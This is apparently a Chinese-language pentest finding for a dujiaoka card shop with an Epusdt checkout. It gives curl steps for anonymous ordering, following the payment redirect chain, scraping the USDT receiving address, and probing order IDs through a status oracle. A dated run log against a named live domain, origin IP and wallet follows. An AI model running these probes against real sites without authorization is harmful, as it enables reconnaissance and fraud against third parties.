# dujiaoka 匿名买家链直通 Epusdt 收银台，明文暴露 USDT 收款地址与金额

## 前置条件
- 目标为 dujiaoka 发卡站 + Epusdt 收银台的组合（本例：dujiaoka 站 005077.xyz @ 173.249.200.64:443，收银台 pay.500322.xyz）。
- 无需账号、无验证码；商品页 /buy/{gid} 匿名可访问，USDT 通道（payway=23, data-name="USDT_TRC20"）存在。
- 若目标域名走 CDN/代理，用 `--resolve 域名:443:源站IP --noproxy '*'` 固定源站直连。

## 复现步骤（curl）
1. 取 _token 与 payway：
   `curl -k --noproxy '*' --resolve dujiaoka.example:443:ORIGIN_IP -c ck.txt https://dujiaoka.example/buy/1`
   → 200，页面含 `name="_token" value=...`、`name="payway" value="23"`，表单无 captcha 字段。
2. 匿名下单：
   `POST /create-order`，body: `_token=<token>&gid=1&by_amount=1&payway=23&email=<EMAIL>&contact=&coupon_code=`
   → 302 `location: /bill/{SN}`（订单号直接可控获得）。
3. 跟随支付重定向链：
   `curl -kL --noproxy '*' -b ck.txt "https://dujiaoka.example/pay-gateway/pay%252Fepusdt/epusdt/{SN}"`
   → 302 `/pay/epusdt/epusdt/{SN}` → 302 `https://<收银台域名>/pay/checkout-counter/{tid}` → 200。
4. 收银台页面抠收款地址与金额（判据）：
   `GET https://<收银台域名>/pay/checkout-counter/{tid}` → 200，
   `id="copy-token" data-clipboard-text="<TRON 收款地址>"`、`id="copy-amount" data-clipboard-text="<应付金额>"`。
5. 订单状态枚举 oracle：
   `GET /pay/check-status/{tid}` → `{"data":{"status":1}}`；
   随机 tid → `{"status_code":10008,"message":"订单不存在"}`，可用于 tid 存在性探测。
6. 链上真实性核验（可选）：
   `GET https://api.trongrid.io/v1/accounts/<收款地址>/transactions/trc20?limit=5`
   → 看 to/value/block_timestamp 是否有近期入账，判断该地址当前是否活跃轮换。

## 失败/不成立的常见原因
- 收银台部署了业务 API 签名校验（/pay/submit-tx-hash 等存在且强验）→ 零付款置单不成立，本条仅剩信息暴露。
- 收银台域名不同族或加了鉴权 → 第 4 步 401/403。
- 站点开了验证码 / create-order 强制登录 → 第 2 步失败。
- submit-tx-hash/confirm/callback 路由 404（本例即如此）说明收银台是"仅静态收银页"的精简部署。

## 本次验证记录（2026-11-13，ARTEX 执行机）
- 匿名 POST /create-order (payway=23) → 302 /bill/SAJF6ZYH9O8QCPJR；
- pay-gateway 链 302→302→ https://pay.500322.xyz/pay/checkout-counter/202611131794583192944611 → 200；
- cash.html 抠出 `TPqSnem6hTqz4hvkoB689TaRkVkzuufo1i` / 3.6 USDT（真凭据样本地址，链上可查）；
- check-status 匿名可轮询，随机 tid 返回 10008 形成 oracle；
- trongrid 证实该地址 2026-11-13 当天收到 3.62 USDT（tx 9a50f92a...），相对旧地址（TSfMJKam... 开头）已轮换 → 收款地址是活动运营地址；
- submit-tx-hash/confirm/callback 均 "Not Found" → 零付款置单面不存在。
- 证据落盘 /opt/artex/data/tasks/15/i14439b/（home.html, buy1-6.html, co.hdr, cash.hdr, cash.html, r_*.txt）。